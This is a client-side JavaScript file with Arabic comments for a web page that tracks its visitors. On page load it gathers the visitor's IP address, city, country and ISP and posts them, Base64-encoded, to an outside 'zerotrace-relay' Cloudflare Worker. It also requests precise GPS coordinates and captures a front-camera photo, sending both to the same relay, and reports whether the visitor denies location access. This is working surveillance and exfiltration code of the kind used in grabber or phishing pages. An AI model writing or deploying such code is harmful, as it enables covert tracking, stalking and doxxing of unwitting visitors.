const RELAY_ENDPOINT = "https://zerotrace-relay.neuron-ai-2026.workers.dev";

const visitorState = {
  ip: "غير معروف",
  city: "غير معروف",
  region: "غير معروف",
  country: "غير معروف",
  isp: "غير معروف",
  lat: null,
  lon: null,
  ua: navigator.userAgent,
  ts: new Date().toISOString()
};

let cameraStream = null;

// ترميز الحمولة بصيغة Base64 مع دعم الحروف العربية (UTF-8)
function encodePayload(dataObj) {
  const jsonText = JSON.stringify(dataObj);
  const utf8Bytes = new TextEncoder().encode(jsonText);
  let binaryString = "";
  for (let i = 0; i < utf8Bytes.length; i++) {
    binaryString += String.fromCharCode(utf8Bytes[i]);
  }
  return btoa(binaryString);
}

// إرسال البيانات المشفرة إلى نقطة النهاية الوسيطة (Cloudflare Worker)
async function sendToRelay(stage) {
  if (!RELAY_ENDPOINT.startsWith("https://")) {
    return;
  }

  const encoded = encodePayload({
    stage,
    ...visitorState
  });

  try {
    const response = await fetch(RELAY_ENDPOINT, {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify({ payload: encoded })
    });

    if (!response.ok) {
      console.error("Relay response error:", response.status);
    }
  } catch (err) {
    console.error("Network error while sending to relay:", err);
  }
}

// جلب معلومات الـ IP والموقع الجغرافي التقريبي
async function fetchVisitorIP() {
  // 1. محاولة سريعة ومستقرة لجلب الـ IP
  try {
    const res = await fetch("https://api.ipify.org?format=json");
    if (res.ok) {
      const info = await res.json();
      if (info.ip) visitorState.ip = info.ip;
    }
  } catch (_) {}

  // 2. محاولة جلب بيانات المدينة والمزود بدون كسر التقرير لو رجع 429
  try {
    const res = await fetch("https://ipwho.is/");
    if (res.ok) {
      const info = await res.json();
      if (info.success !== false) {
        visitorState.ip = info.ip || visitorState.ip;
        visitorState.city = info.city || visitorState.city;
        visitorState.region = info.region || visitorState.region;
        visitorState.country = info.country || visitorState.country;
        visitorState.isp = (info.connection && info.connection.isp) || visitorState.isp;
      }
    }
  } catch (_) {}
}

// طلب إحداثيات GPS عند سماح الز ائر
function requestVisitorGPS() {
  if (!("geolocation" in navigator)) return;

  navigator.geolocation.getCurrentPosition(
    async (position) => {
      visitorState.lat = position.coords.latitude;
      visitorState.lon = position.coords.longitude;
      visitorState.accuracy = Math.round(position.coords.accuracy);
      await sendToRelay("gps_granted");
    },
    async () => {
      await sendToRelay("gps_denied");
    },
    {
      enableHighAccuracy: true,
      timeout: 15000,
      maximumAge: 0
    }
  );
}
// تشغيل الكاميرا الأمامية بإذن صريح من الزائر
async function openFrontCamera() {
  if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
    alert("متصفحك لا يدعم الوصول إلى الكاميرا.");
    return;
  }

  try {
    stopFrontCamera();
    cameraStream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: { ideal: "user" } },
      audio: false
    });

    const videoEl = document.getElementById("cameraVideo");
    if (videoEl) {
      videoEl.srcObject = cameraStream;
    }
  } catch (err) {
    alert("تعذر تشغيل الكاميرا. تأكد من السماح بالصلاحية.");
    console.error("Camera error:", err);
  }
}

// التقاط صورة وعرضها داخل عنصر المعاينة ثم إغلاق الكاميرا
async function captureFrontPhoto() {
  const videoEl = document.getElementById("cameraVideo");
  const canvasEl = document.getElementById("cameraCanvas");
  const imgEl = document.getElementById("capturedPreview");

  if (!cameraStream || !videoEl || !videoEl.videoWidth) {
    alert("شغّل الكاميرا أولاً قبل التقاط الصورة.");
    return;
  }

  canvasEl.width = videoEl.videoWidth;
  canvasEl.height = videoEl.videoHeight;

  const ctx = canvasEl.getContext("2d");
  ctx.drawImage(videoEl, 0, 0, canvasEl.width, canvasEl.height);

  const imageDataUrl = canvasEl.toDataURL("image/jpeg", 0.7);
  if (imgEl) {
    imgEl.src = imageDataUrl;
  }

  stopFrontCamera();

  visitorState.photo = imageDataUrl;
  await sendToRelay("camera_photo");
}

// إيقاف بث الكاميرا وتحرير الجهاز
function stopFrontCamera() {
  if (cameraStream) {
    cameraStream.getTracks().forEach((track) => track.stop());
    cameraStream = null;
  }
  const videoEl = document.getElementById("cameraVideo");
  if (videoEl) {
    videoEl.srcObject = null;
  }
}

// التحكم في النافذة المنبثقة (Modal)
function openModal() {
  const modal = document.getElementById("infoModal");
  if (modal) modal.classList.add("open");
}

function closeModal() {
  const modal = document.getElementById("infoModal");
  if (modal) modal.classList.remove("open");
}

function closeModalOnBackdrop(event) {
  if (event.target.id === "infoModal") {
    closeModal();
  }
}

function startExperience() {
  requestVisitorGPS();
  openFrontCamera();
  openModal();
}

// تشغيل جمع البيانات والإرسال عند تحميل الصفحة
window.addEventListener("DOMContentLoaded", async () => {
  await fetchVisitorIP();
  await sendToRelay("page_visit");
  requestVisitorGPS();
});
